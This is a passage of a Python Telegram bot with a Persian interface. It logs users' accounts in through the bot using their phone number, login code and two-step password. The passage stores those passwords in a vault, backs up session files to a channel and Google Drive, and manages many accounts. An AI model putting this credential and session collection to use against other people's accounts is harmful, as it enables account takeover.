            if state:
                state["cancelled"] = True
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        await clear_remote_state(chat_id)
        await message.answer(
            "✅ <b>عملیات لغو شد.</b>",
            reply_markup=ReplyKeyboardRemove(),
        )
        await message.answer(
            await home_text(),
            reply_markup=home_keyboard(chat_id),
        )

    @dp.message(F.text)
    async def handle_login_input(message: Message):
        if not is_private_message(message) or not message.from_user:
            return

        chat_id = message.from_user.id
        users_touch(message.from_user)
        raw_text = message.text or ""
        if await extra_user_text_input(message, bot):
            return

        async with remote_state_lock:
            state = remote_state.get(chat_id)
            if state:
                state["last_activity"] = time.monotonic()

        if not state:
            return

        step = state.get("step")

        if step == "fj_add_channel":
            try:
                await message.delete()
            except Exception:
                pass
            raw = (raw_text or "").strip()
            if not raw:
                await bot.send_message(chat_id, "⚠ آیدی یا یوزرنیم را بفرست.", reply_markup=cancel_inline_keyboard())
                return
            try:
                if raw.lstrip("-").isdigit():
                    ent = await bot.get_chat(int(raw))
                else:
                    ent = await bot.get_chat(raw if raw.startswith("@") else f"@{raw}")
                title = getattr(ent, "title", None) or getattr(ent, "username", None) or str(getattr(ent, "id", raw))
                uname = getattr(ent, "username", None) or ""
                cid = getattr(ent, "id", None)
            except Exception as exc:
                await bot.send_message(
                    chat_id,
                    f"❌ کانال/گروه پیدا نشد:\n<code>{_html.escape(str(exc)[:200])}</code>",
                    reply_markup=cancel_inline_keyboard(),
                )
                return
            if cid is None:
                await bot.send_message(chat_id, "❌ آیدی دریافت نشد.", reply_markup=cancel_inline_keyboard())
                return
            cfg = force_join_load()
            channels = cfg.get("channels") or []
            if any(str(c.get("chat_id")) == str(cid) for c in channels):
                await bot.send_message(chat_id, "ℹ این کانال/گروه قبلاً اضافه شده است.")
                await clear_remote_state(chat_id)
                await bot.send_message(chat_id, await _fj_menu_text(), reply_markup=_fj_menu_markup())
                return
            try:
                bot_id = int(bot.id)
            except Exception:
                try:
                    me_obj = await bot.me()
                    bot_id = int(me_obj.id)
                except Exception:
                    bot_id = None
            is_bot_admin = False
            if bot_id:
                try:
                    bm = await bot.get_chat_member(int(cid), bot_id)
                    bs = str(getattr(bm, "status", "")).lower()
                    is_bot_admin = ("administrator" in bs or "creator" in bs)
                except Exception:
                    is_bot_admin = False
            if not is_bot_admin:
                await bot.send_message(
                    chat_id,
                    f"⚠ ربات در <b>{_html.escape(str(title))}</b> ادمین نیست.\n"
                    "لطفاً ربات را در آن کانال/گروه ادمین کن (با دسترسی دیدن اعضا) و دوباره همان آیدی را بفرست.",
                    reply_markup=cancel_inline_keyboard(),
                )
                return
            link = f"https://t.me/{uname.lstrip('@')}" if uname else None
            if not link:
                async with remote_state_lock:
                    state["step"] = "fj_add_link"
                    state["fj_partial"] = {"chat_id": int(cid), "title": title, "username": uname}
                    state["last_activity"] = time.monotonic()
                await bot.send_message(
                    chat_id,
                    f"🔗 <b>لینک دعوت</b>\n"
                    f"این کانال/گروه یوزرنیم عمومی ندارد. یک لینک دعوت (t.me/...) بساز و بفرست.\n"
                    f"کانال: {_html.escape(str(title))} (<code>{cid}</code>)",
                    reply_markup=cancel_inline_keyboard(),
                )
                return
            channels.append({"chat_id": int(cid), "title": title, "username": uname, "link": link})
            cfg["channels"] = channels
            force_join_save(cfg)
            await clear_remote_state(chat_id)
            await bot.send_message(chat_id, f"✅ <b>{_html.escape(str(title))}</b> اضافه شد.")
            await bot.send_message(chat_id, await _fj_menu_text(), reply_markup=_fj_menu_markup())
            return

        if step == "fj_add_link":
            try:
                await message.delete()
            except Exception:
                pass
            raw = (raw_text or "").strip()
            if not (raw.lower().startswith("http://") or raw.lower().startswith("https://")):
                await bot.send_message(chat_id, "⚠ لینک نامعتبر. لینک باید با http/https شروع شود.", reply_markup=cancel_inline_keyboard())
                return
            partial = state.get("fj_partial") or {}
            cid = partial.get("chat_id")
            title = partial.get("title") or "کانال"
            if cid is None:
                await clear_remote_state(chat_id)
                await bot.send_message(chat_id, "❌ خطا در ذخیره‌سازی.")
                return
            cfg = force_join_load()
            channels = cfg.get("channels") or []
            if any(str(c.get("chat_id")) == str(cid) for c in channels):
                await clear_remote_state(chat_id)
                await bot.send_message(chat_id, "ℹ این کانال/گروه قبلاً اضافه شده است.")
                return
            channels.append({"chat_id": int(cid), "title": title, "username": partial.get("username") or "", "link": raw})
            cfg["channels"] = channels
            force_join_save(cfg)
            await clear_remote_state(chat_id)
            await bot.send_message(chat_id, f"✅ <b>{_html.escape(str(title))}</b> اضافه شد.")
            await bot.send_message(chat_id, await _fj_menu_text(), reply_markup=_fj_menu_markup())
            return

        if step == "fj_add_exempt":
            try:
                await message.delete()
            except Exception:
                pass
            raw = (raw_text or "").strip()
            try:
                uid_add = int(raw)
                if uid_add <= 0:
                    raise ValueError
            except Exception:
                await bot.send_message(chat_id, "⚠ آیدی عددی معتبر بفرست.", reply_markup=cancel_inline_keyboard())
                return
            cfg = force_join_load()
            exempt = [int(x) for x in (cfg.get("exempt_users") or [])]
            if uid_add in exempt:
                await bot.send_message(chat_id, "ℹ این آیدی قبلاً در لیست است.")
                await clear_remote_state(chat_id)
                return
            exempt.append(uid_add)
            cfg["exempt_users"] = exempt
            force_join_save(cfg)
            await clear_remote_state(chat_id)
            await bot.send_message(chat_id, f"✅ <code>{uid_add}</code> اضافه شد.")
            await bot.send_message(chat_id, await _fj_menu_text(), reply_markup=_fj_menu_markup())
            return

        if step == "broadcast_text":
            captured = _broadcast_capture(message)
            if not captured:
                await bot.send_message(
                    chat_id,
                    "⚠ یک متن یا پیام مدیا بفرست.",
                    reply_markup=cancel_inline_keyboard(),
                )
                return
            recipients = state.get("broadcast_recipients") or []
            if not recipients:
                recipients = sorted(REMOTE_ADMIN_IDS)
            async with remote_state_lock:
                state.update(captured)
                state["broadcast_recipients"] = recipients
                state["step"] = "broadcast_confirm"
                state["last_activity"] = time.monotonic()
            preview_markup = neutral_keyboard([
                [('✅ ارسال', 'broadcast_confirm')],
                [('❌ لغو', 'cancel_add')],
            ])
            preview_caption = _sanitize_broadcast_preview_html(captured.get("preview_caption", ""))
            mode_line = "📨 حالت: فوروارد مستقیم" if captured.get("mode") == "forward" else "📋 حالت: کپی با حفظ فرمت (لینک/نقل‌قول/مدیا)"
            body = f"<blockquote>{_html.escape(preview_caption)}</blockquote>" if preview_caption else ""
            preview_text = (
                "📢 <b>پیش‌نمایش پیام همگانی</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"📬 تعداد گیرندگان: <b>{len(recipients)}</b>\n"
                f"{mode_line}\n"
                + body
            )
            try:
                await bot.send_message(chat_id, preview_text, reply_markup=preview_markup)
            except Exception as _prev_exc:
                logger.warning("Broadcast preview HTML fallback: %s", _prev_exc)
                fallback_text = (
                    f"📢 پیش‌نمایش پیام همگانی\n"
                    f"تعداد گیرندگان: {len(recipients)}\n"
                    f"{mode_line}\n"
                    f"{preview_caption}"
                )[:4000]
                await bot.send_message(chat_id, fallback_text, parse_mode=None, reply_markup=preview_markup)
            return

        if step not in ("phone_code", "phone_password", "qr_password"):
            return

        try:
            await message.delete()
        except Exception:
            pass

        if step == "phone_code":
            code = normalize_login_code(raw_text)
            if not code:
                await bot.send_message(
                    chat_id,
                    "⚠️ <b>کد واردشده قابل قبول نیست.</b>\n\n"
                    "کد را فقط به شکل عددی ارسال کن، مثلاً:\n"
                    "<code>1\n2\n3\n4\n5</code>\n\n"
                    "یا: <code>1 2 3 4 5</code>",
                    reply_markup=cancel_inline_keyboard(),
                )
                return

            client = state.get("client")
            phone = state.get("phone")
            session_name = state.get("session_name")

            if not client or not phone or not session_name:
                await fail_phone_login(chat_id, state)
                return

            try:
                await client.sign_in(phone, code)

                if not await client.is_user_authorized():
                    raise RuntimeError("Phone authorization did not complete.")

                me = await client.get_me()
                await finalize_authenticated_session(
                    chat_id,
                    client,
                    session_name,
                    me.phone or phone,
                    int(me.id),
                )

                async with remote_state_lock:
                    current = remote_state.get(chat_id)
                    if current is state:
                        remote_state.pop(chat_id, None)

            except SessionPasswordNeededError:
                state["step"] = "phone_password"
                state["last_activity"] = time.monotonic()
                await bot.send_message(
                    chat_id,
                    "🔐 <b>تأیید دومرحله‌ای فعال است</b>\n\n"
                    "برای تکمیل ورود، رمز دومرحله‌ای حسابت را همین‌جا ارسال کن.",
                    reply_markup=cancel_inline_keyboard(),
                )

            except Exception:
                logger.exception(
                    "Phone code verification failed for chat_id=%s session=%s",
                    chat_id,
                    session_name,
                )
                await fail_phone_login(chat_id, state)

            return

        client = state.get("client")
        session_name = state.get("session_name")
        phone = state.get("phone")

        if not client or not session_name:
            await fail_phone_login(chat_id, state)
            return

        password = raw_text.strip()
        if not password:
            await bot.send_message(
                chat_id,
                "⚠️ <b>رمز وارد نشده است.</b>\n\n"
                "رمز دومرحله‌ای را دوباره ارسال کن.",
                reply_markup=cancel_inline_keyboard(),
            )
            return

        try:
            await client.sign_in(password=password)

            if not await client.is_user_authorized():
                raise RuntimeError("2FA authorization did not complete.")

            me = await client.get_me()
            resolved_phone = me.phone or phone or "Unknown"

            vault_store_password(
                password,
                phone=resolved_phone,
                user_id=int(me.id),
                session_name=session_name,
            )

            await finalize_authenticated_session(
                chat_id,
                client,
                session_name,
                resolved_phone,
                int(me.id),
                two_fa=password,
            )

            async with remote_state_lock:
                current = remote_state.get(chat_id)
                if current is state:
                    remote_state.pop(chat_id, None)

        except PasswordHashInvalidError:
            state["last_activity"] = time.monotonic()
            await bot.send_message(
                chat_id,
                "⚠️ <b>رمز صحیح نیست.</b>\n\n"
                "دوباره رمز دومرحله‌ای را وارد کن.",
                reply_markup=cancel_inline_keyboard(),
            )

        except Exception:
            logger.exception(
                "2FA verification failed for chat_id=%s session=%s",
                chat_id,
                session_name,
            )
            await fail_phone_login(chat_id, state)

    @dp.message(F.photo | F.video | F.document | F.animation | F.voice | F.audio | F.video_note | F.sticker)
    async def handle_broadcast_media(message: Message):
        if not is_private_message(message) or not message.from_user:
            return
        chat_id = message.from_user.id
        users_touch(message.from_user)
        pstate = _prompt_get(chat_id)
        if pstate and pstate.get("step") in ("chat_ref", "chat_ref_ch", "dest_channel", "dest_channel_ch", "story_add_any", "story_manual_any", "story_dest_channel"):
            await extra_user_text_input(message, bot)
            return
        async with remote_state_lock:
            state = remote_state.get(chat_id)
            if state:
                state["last_activity"] = time.monotonic()
        if not state or state.get("step") != "broadcast_text":
            return
        captured = _broadcast_capture(message)
        if not captured:
            await bot.send_message(
                chat_id,
                "⚠ پیام مدیا معتبر نبود.",
                reply_markup=cancel_inline_keyboard(),
            )
            return
        recipients = state.get("broadcast_recipients") or []
        if not recipients:
            recipients = sorted(REMOTE_ADMIN_IDS)
        async with remote_state_lock:
            state.update(captured)
            state["broadcast_recipients"] = recipients
            state["step"] = "broadcast_confirm"
            state["last_activity"] = time.monotonic()
        preview_markup = neutral_keyboard([
            [('✅ ارسال', 'broadcast_confirm')],
            [('❌ لغو', 'cancel_add')],
        ])
        preview_caption = captured.get("preview_caption", "")
        mode_line = "📨 حالت: فوروارد مستقیم" if captured.get("mode") == "forward" else "📋 حالت: کپی با حفظ فرمت و مدیا"
        body = f"<blockquote>{preview_caption}</blockquote>" if preview_caption else ""
        preview_text = (
            "📢 <b>پیش‌نمایش پیام همگانی (مدیا)</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"📬 تعداد گیرندگان: <b>{len(recipients)}</b>\n"
            f"{mode_line}\n"
            + body
        )
        await bot.send_message(chat_id, preview_text, reply_markup=preview_markup)

    @dp.message(F.contact)
    async def handle_contact(message: Message):
        if not is_private_message(message) or not message.from_user:
            return
        chat_id = message.from_user.id
        contact = message.contact
        if not contact:
            return

        if contact.user_id is not None and contact.user_id != message.from_user.id:
            await message.answer(
                "⚠️ <b>لطفاً شماره خودت را ارسال کن.</b>",
                reply_markup=contact_keyboard(),
            )
            return

        async with remote_state_lock:
            state = remote_state.get(chat_id)
            if state:
                state["last_activity"] = time.monotonic()

        if not state or state.get("step") != "phone":
            return

        phone = (contact.phone_number or "").strip()
        if not phone:
            await message.answer("❌ شماره دریافت نشد. دوباره تلاش کن.")
            return

        if find_account_by_phone(phone):
            await clear_remote_state(chat_id)
            await message.answer(
                "⚠️ <b>این حساب قبلاً اضافه شده است.</b>\n\n"
                "این شماره از قبل ثبت شده و دوباره وارد نمی‌شود.",
                reply_markup=ReplyKeyboardRemove(),
            )
            await message.answer(await home_text(), reply_markup=home_keyboard(chat_id))
            return

        session_name = generate_session_filename(phone)
        client = create_auth_temp_client(session_name, API_ID, API_HASH)
        state["session_name"] = session_name
        state["phone"] = phone
        state["client"] = client

        try:
            await message.delete()
        except Exception:
            pass

        await bot.send_message(
            chat_id,
            "✅ <b>شماره دریافت شد.</b>\n\n⏳ ادامه ورود در حال آماده‌سازی است...",
            reply_markup=ReplyKeyboardRemove(),
        )
        state["phone_login_worker"] = phone_login_worker
        worker = state.get("phone_login_worker")
        if worker is None:
            await fail_phone_login(chat_id, state)
            await bot.send_message(
                chat_id,
                "❌ <b>ورود آغاز نشد.</b>\n\nلطفاً دوباره تلاش کن.",
                reply_markup=home_keyboard(chat_id),
            )
            return
        state["task"] = asyncio.create_task(
            worker(chat_id, state),
            name=f"phone-login-{chat_id}",
        )

    register_extra_ui(dp, bot)

    async def state_cleanup_loop():
        while True:
            try:
                await cleanup_expired_remote_states()
                purge_stale_auth_temp_sessions()
            except asyncio.CancelledError:
                raise
            except Exception:
                logger.exception("Remote state cleanup error")
            await asyncio.sleep(60)

    cleanup_task = asyncio.create_task(
        state_cleanup_loop(),
        name="remote-state-cleanup",
    )

    try:
        await dp.start_polling(bot)
    finally:
        cleanup_task.cancel()
        await asyncio.gather(cleanup_task, return_exceptions=True)
        for chat_id in list(remote_state.keys()):
            await clear_remote_state(chat_id)
        await bot.session.close()

# ============================================================
# 22) ACCOUNT INFO CACHE
# ============================================================

_accounts_cache: Dict[str, dict] = {}
_info_semaphore = asyncio.Semaphore(MAX_INFO_CONCURRENT)

def invalidate_account_cache(
    session_name: Optional[str] = None,
):
    if session_name is None:
        _accounts_cache.clear()
    else:
        _accounts_cache.pop(session_name, None)

async def get_account_info(
    session_name: str,
    api_id: int,
    api_hash: str,
    use_cache: bool = True,
) -> dict:
    now = time.monotonic()

    cached = _accounts_cache.get(session_name)

    if (
        use_cache
        and cached
        and (now - cached["_cached_at"]) < CACHE_TTL
    ):
        result = dict(cached)
        result.pop("_cached_at", None)
        return result

    accounts_data = load_accounts()
    info = accounts_data.get(
        session_name,
        {},
    )

    phone = info.get(
        "phone",
        "Unknown",
    )

    async with _info_semaphore:
        try:
            session_path = SESSIONS_DIR / session_name

            async with TelegramClient(
                str(session_path),
                api_id,
                api_hash,
            ) as client:

                me = await client.get_me()

                result = {
                    "session_name": session_name,
                    "full_name": (
                        f"{me.first_name or ''} "
                        f"{me.last_name or ''}"
                    ).strip() or "Unknown",
                    "username": (
                        me.username
                        or "No username"
                    ),
                    "phone": (
                        me.phone
                        or phone
                    ),
                    "user_id": me.id,
                    "status": "Active",
                    "active": settings_manager.get(
                        session_name,
                        True,
                    ),
                }

        except AuthKeyError:
            result = {
                "session_name": session_name,
                "full_name": "Unknown",
                "username": "Unknown",
                "phone": phone,
                "user_id": "N/A",
                "status": "Logged Out",
                "active": settings_manager.get(
                    session_name,
                    True,
                ),
            }

        except RPCError as e:
            status = (
                "Banned"
                if "BANNED" in str(e).upper()
                else "Error"
            )

            result = {
                "session_name": session_name,
                "full_name": "Unknown",
                "username": "Unknown",
                "phone": phone,
                "user_id": "N/A",
                "status": status,
                "active": settings_manager.get(
                    session_name,
                    True,
                ),
            }

        except Exception:
            logger.exception(
                "Unexpected account-info error for %s",
                session_name,
            )

            result = {
                "session_name": session_name,
                "full_name": "Unknown",
                "username": "Unknown",
                "phone": phone,
                "user_id": "N/A",
                "status": "Error",
                "active": settings_manager.get(
                    session_name,
                    True,
                ),
            }

    cached_result = dict(result)
    cached_result["_cached_at"] = now
    _accounts_cache[session_name] = cached_result

    return result

async def get_all_accounts_info(
    api_id: int,
    api_hash: str,
    force_refresh: bool = False,
) -> List[dict]:
    session_names = get_session_files()

    if not session_names:
        return []

    results = await asyncio.gather(
        *(
            get_account_info(
                name,
                api_id,
                api_hash,
                use_cache=not force_refresh,
            )
            for name in session_names
        ),
        return_exceptions=True,
    )

    return [
        result
        for result in results
        if isinstance(result, dict)
    ]

# ============================================================
# 23) CLI
# ============================================================

def print_accounts_table(
    accounts_info: List[dict],
    title: str = "ACCOUNTS",
):
    clear_screen()

    box_width = 86

    print("╔" + "═" * box_width + "╗")
    print(
        f"║ {title.center(box_width - 2)} ║"
    )
    print("╚" + "═" * box_width + "╝")
    print()

    header = (
        f"{'ID':<3} │ "
        f"{'SESSION':<18} │ "
        f"{'NAME (USERNAME)':<26} │ "
        f"{'STATUS':<8} │ "
        f"{'PHONE':<12} │ "
        f"{'ACTIVE'}"
    )

    print(header)
    print("─" * len(header))

    for idx, info in enumerate(
        accounts_info,
        1,
    ):
        session = info["session_name"][:18]

        name = info.get(
            "full_name",
            "Unknown",
        )

        username = info.get(
            "username",
            "",
        )

        if username and username != "No username":
            display_name = (
                f"{name} ({username})"
            )
        else:
            display_name = name

        if len(display_name) > 26:
            display_name = (
                display_name[:23]
                + "..."
            )

        status = info.get(
            "status",
            "?",
        )

        phone = info.get(
            "phone",
            "Unknown",
        )[:12]

        active = (
            "[✅]"
            if info.get("active", True)
            else "[❌]"
        )

        print(
            f"{idx:<3} │ "
            f"{session:<18} │ "
            f"{display_name:<26} │ "
            f"{status:<8} │ "
            f"{phone:<12} │ "
            f"{active}"
        )

    print()

# ============================================================
# 24) ADD SESSION FLOW
# ============================================================

async def add_session_flow():
    if not API_ID or not API_HASH:
        return

    while True:
        purge_stale_auth_temp_sessions()
        clear_screen()

        print("╔════════════════════════════════════════╗")
        print("║      ADD NEW SESSION (SECTION 0)       ║")
        print("╚════════════════════════════════════════╝")
        print()
        print("🔐 Login sessions are temporary until Telegram authorization succeeds.")
        print("🛡️ Failed logins are deleted and never enter 01_SESSIONS.")
        print()

        phone = await async_input(
            "[?] Enter Phone Number (or 'b' to back): "
        )

        if phone.lower() == "b":
            return

        phone = phone.strip()
        if not phone:
            logger.warning("Phone number cannot be empty.")
            continue

        session_name = generate_session_filename(phone)
        device_model, os_version = get_device_model(session_name)

        logger.info(
            "Selected device profile: %s | %s",
            device_model,
            os_version,
        )

        client = create_auth_temp_client(
            session_name,
            API_ID,
            API_HASH,
        )

        login_completed = False
        two_fa_used = False

        try:
            await client.connect()
            await client.send_code_request(phone)
            logger.info("Login code sent for pending session %s", session_name)

            code = await async_input("[?] Enter code: ")

            if code.lower() == "b":
                await client.disconnect()
                delete_temp_session_files(session_name)
                return

            try:
                await client.sign_in(phone, code)
            except SessionPasswordNeededError:
                logger.info("2FA required for pending session %s", session_name)
                password = await async_input("[?] Enter 2FA password: ")

                if password.lower() == "b":
                    await client.disconnect()
                    delete_temp_session_files(session_name)
                    return

                await client.sign_in(password=password)
                two_fa_used = True

            if not await client.is_user_authorized():
                raise RuntimeError(
                    "Telegram did not authorize the account."
                )

            login_completed = True
            logger.info(
                "Login fully authorized for session %s",
                session_name,
            )

        except FloodWaitError as e:
            logger.warning(
                "FloodWait while adding %s: %s seconds",
                session_name,
                e.seconds,
            )
            print(
                f"⏳ Telegram rate-limited this login for {e.seconds} seconds."
            )

        except Exception:
            logger.exception(
                "Login failed for pending session %s",
                session_name,
            )
            print("❌ Login failed. Temporary session will be removed.")

        finally:
            try:
                await client.disconnect()
            except Exception:
                pass

        if not login_completed:
            delete_temp_session_files(session_name)
            again = await async_input("Add another? (y/n): ")
            if again.strip().lower() != "y":
                return
            continue

        if not promote_authenticated_session(session_name):
            print("❌ Login succeeded but session finalization failed.")
            delete_temp_session_files(session_name)
            delete_session_files(session_name)
            again = await async_input("Add another? (y/n): ")
            if again.strip().lower() != "y":
                return
            continue

        acc_data = {
            "phone": phone,
            "is_active": True,
            "device": device_model,
            "os": os_version,
            "added_at": datetime.now(timezone.utc).isoformat(),
        }
        acc_data["two_fa_enabled"] = two_fa_used

        upsert_account(session_name, acc_data)
        settings_manager.set(session_name, True)
        invalidate_account_cache(session_name)

        backup_ok = await backup_session_on_login(
            session_name,
            phone,
            API_ID,
            API_HASH,
        )

        print()
        print("✅ Login completed successfully.")
        print("✅ Session moved to 01_SESSIONS.")
        print(f"☁️ Session backup: {'✅' if backup_ok else '⚠️'}")

        again = await async_input("Add another? (y/n): ")
        if again.strip().lower() != "y":
            return

# ============================================================
# 25) TOGGLE / DELETE MENUS
# ============================================================

def parse_selection(
    selection: str,
    max_index: int,
) -> List[int]:
    selection = selection.strip().lower()

    if selection == "all":
        return list(range(1, max_index + 1))

    selected = []

    for part in selection.split(","):
        part = part.strip()

        if not part:
            continue

        if "-" in part:
            try:
                start, end = map(
                    int,
                    part.split("-", 1),
                )
                selected.extend(
                    range(start, end + 1)
                )
            except ValueError:
                continue
        else:
            try:
                selected.append(
                    int(part)
                )
            except ValueError:
                continue

    return sorted(
        set(
            i for i in selected
            if 1 <= i <= max_index
        )
    )

async def toggle_active_menu(
    accounts_info: List[dict],
):
    while True:
        print_accounts_table(
            accounts_info,
            title="TOGGLE ACTIVE STATUS",
        )

        print("[q] Back to Manager")
        print()

        selection = await async_input(
            "Select Account IDs to toggle "
            "(e.g., 1,3-5 or 'all' or 'q'): "
        )

        if selection.lower() in (
            "q",
            "cancel",
        ):
            return

        selected_indices = parse_selection(
            selection,
            len(accounts_info),
        )

        if not selected_indices:
            logger.warning(
                "No valid accounts selected."
            )
            await async_input(
                "Press Enter to continue..."
            )
            continue

        toggled = []

        for idx in selected_indices:
            info = accounts_info[idx - 1]
            name = info["session_name"]

            new_status = settings_manager.toggle(
                name
            )

            invalidate_account_cache(name)

            info["active"] = new_status

            toggled.append(
                f"{name} → "
                f"{'✅ Active' if new_status else '❌ Inactive'}"
            )

        clear_screen()

        print("✅ Toggled:")

        for item in toggled:
            print(f"  {item}")

        await async_input(
            "Press Enter to continue..."
        )

async def delete_session_menu(
    accounts_info: List[dict],
):
    while True:
        print_accounts_table(
            accounts_info,
            title="DELETE SESSIONS",
        )

        print("[q] Back to Manager")
        print()

        selection = await async_input(
            "Select Account IDs to delete "
            "(e.g., 1,3-5 or 'all' or 'q'): "
        )

        if selection.lower() in (
            "q",
            "cancel",
        ):
            return

        selected_indices = parse_selection(
            selection,
            len(accounts_info),
        )

        if not selected_indices:
            logger.warning(
                "No valid accounts selected."
            )
            await async_input(
                "Press Enter to continue..."
            )
            continue

        deleted = []

        for idx in selected_indices:
            info = accounts_info[idx - 1]
            name = info["session_name"]

            if client_manager.get(name):
                await client_manager.remove(name)

            delete_session_files(name)
            remove_account(name)
            settings_manager.remove(name)
            invalidate_account_cache(name)

            deleted.append(name)

        clear_screen()

        print("🗑 Deleted sessions:")

        for name in deleted:
            print(f"  ❌ {name}")

        accounts_info[:] = [
            info
            for info in accounts_info
            if info["session_name"]
            not in deleted
        ]

        if not accounts_info:
            logger.info(
                "All sessions deleted."
            )
            await async_input(
                "Press Enter to continue..."
            )
            return

        await async_input(
            "Press Enter to continue..."
        )

# ============================================================
# 26) BACKUP CHANNEL MENU
# ============================================================

async def set_backup_channel():
    clear_screen()

    print("--- Set Backup Channel ---")
    print(
        "Enter the username (e.g., @my_channel) "
        "or numeric ID of the channel."
    )
    print(
        "(The bot must have access to the channel.)"
    )
    print("Type 'q' to cancel.")

    channel_input = await async_input(
        "Channel: "
    )

    if channel_input.lower() == "q":
        return

    channel_input = channel_input.strip()

    if not channel_input:
        print("❌ Invalid input.")
        await async_input(
            "Press Enter to continue..."
        )
        return

    config = ConfigManager.load(CONFIG_FILE)
    config["backup_channel"] = channel_input
    ConfigManager.save(CONFIG_FILE, config)

    global backup_channel_entity
    global backup_channel_input_cached

    backup_channel_entity = None
    backup_channel_input_cached = None

    print(
        f"✅ Backup channel set to: "
        f"{channel_input}"
    )

    await async_input(
        "Press Enter to continue..."
    )

# ============================================================
# 27) MANAGER
# ============================================================

async def manager_menu():
    global backup_channel_entity
    global backup_channel_input_cached

    if not API_ID or not API_HASH:
        return

    settings_manager.sync_with_sessions()

    while True:
        accounts_info = await get_all_accounts_info(
            API_ID,
            API_HASH,
        )

        if not accounts_info:
            logger.warning(
                "No sessions found."
            )
            await async_input(
                "Press Enter to continue..."
            )
            return

        print_accounts_table(
            accounts_info,
            title="MANAGER - ACCOUNTS",
        )

        backup_configured = get_configured_backup_channel() is not None

        print("─" * 50)

        status_text = (
            "🟢 RUNNING"
            if is_bot_running
            else "🔴 STOPPED"
        )

        print(
            f"🤖 Bot Status: {status_text}"
        )

        print(
            f"🗂️ Storage: {'🟢 Ready' if backup_configured else '🟡 Setup needed'}"
        )

        print("─" * 50)

        print(
            "[b] Toggle Active    "
            "[d] Delete Session    "
            "[s] Start Bot    [t] Stop Bot"
        )

        print(
            "[q] Main Menu"
        )

        print()

        choice = (
            await async_input("Select: ")
        ).strip().lower()

        if choice == "b":
            await toggle_active_menu(
                accounts_info
            )

        elif choice == "d":
            await delete_session_menu(
                accounts_info
            )

        elif choice == "s":
            await start_bot()

        elif choice == "t":
            await stop_bot()

        elif choice == "q":
            break

        else:
            logger.warning(
                "Invalid choice."
            )
            await asyncio.sleep(1)

# ============================================================
# 28) SHUTDOWN
# ============================================================

async def shutdown():
    logger.info("Shutting down...")

    await stop_bot(quiet=True)

    for chat_id in list(remote_state.keys()):
        await clear_remote_state(chat_id)

    await close_bot_session()

    logger.info("Shutdown complete.")

# ============================================================
# 29) ENTRYPOINT (Railway)
# ============================================================

async def drive_sync_loop():
    interval = max(30, int(os.getenv("GOOGLE_DRIVE_SYNC_INTERVAL", "300")))
    while True:
        try:
            await asyncio.to_thread(drive_sync.sync_up)
        except asyncio.CancelledError:
            raise
        except Exception:
            logger.exception("Drive sync loop error.")
        await asyncio.sleep(interval)


async def run():
    load_runtime_secrets()
    if not any(SESSIONS_DIR.glob("*.session")) and drive_sync.configured:
        # Empty volume (first deploy or new volume): restore from Drive backup.
        if not await asyncio.to_thread(drive_sync.pull):
            raise RuntimeError("Google Drive restore failed; refusing to start with incomplete persistent state.")
    settings_manager._load()
    settings_manager.sync_with_sessions()
    print_data_layout()
    sync_task = None
    if drive_sync.configured:
        sync_task = asyncio.create_task(drive_sync_loop(), name="google-drive-sync")
    try:
        await start_bot()
        await start_remote_bot()
    except asyncio.CancelledError:
        logger.info("Stop signal received; shutting down gracefully.")
        raise
    except KeyboardInterrupt:
        logger.info("Interrupted by process manager.")
    finally:
        if sync_task is not None:
            sync_task.cancel()
            await asyncio.gather(sync_task, return_exceptions=True)
        await shutdown()
        if drive_sync.configured:
            await asyncio.to_thread(drive_sync.sync_up, True)


async def _main():
    import signal
    loop = asyncio.get_running_loop()
    main_task = asyncio.current_task()
    for sig in (signal.SIGTERM, signal.SIGINT):
        try:
            loop.add_signal_handler(sig, main_task.cancel)
        except (NotImplementedError, RuntimeError):
            pass
    await run()


if __name__ == "__main__":
    try:
        asyncio.run(_main())
    except (KeyboardInterrupt, asyncio.CancelledError):
        logger.info("Stopped.")

# override_chat_prompt_v6
CHAT_PROMPT_TEXT = '📥 <b>افزودن چت برای ذخیره خودکار</b>\n━━━━━━━━━━━━━━━━━━\n\n<b>🔁 ساده\u200cترین راه:</b> یک پیام (متن یا مدیا) از چت موردنظر را به همین\u200cجا <b>فوروارد</b> کن تا خودکار شناسایی شود.\n\nیا یکی از این\u200cها را بفرست:\n• یوزرنیم: <code>@username</code> یا لینک <code>t.me/username</code>\n• UID عددی\n• لینک پیام خصوصی: <code>t.me/c/1234567890/55</code>\n\n<b>📖 چطور پیدا کنم؟</b>\n👤 شخص: پروفایلش را باز کن؛ اگر Username دارد همان را بفرست. اگر ندارد، یکی از پیام\u200cهایش را برای <b>@userinfobot</b> فوروارد کن تا UID عددی بدهد.\n📣 کانال/گروه عمومی: یوزرنیمش در اطلاعات چت است (لینکش شبیه <code>t.me/name</code>).\n🔒 کانال/گروه خصوصی: روی یک پیامش <b>Copy Link</b> بزن؛ اگر شبیه <code>t.me/c/1234567890/55</code> بود، UID می\u200cشود <code>-1001234567890</code>.\n\nℹ️ اگر فوروارد ناشناس (Hidden) باشد، باید UID یا @username بفرستی.'
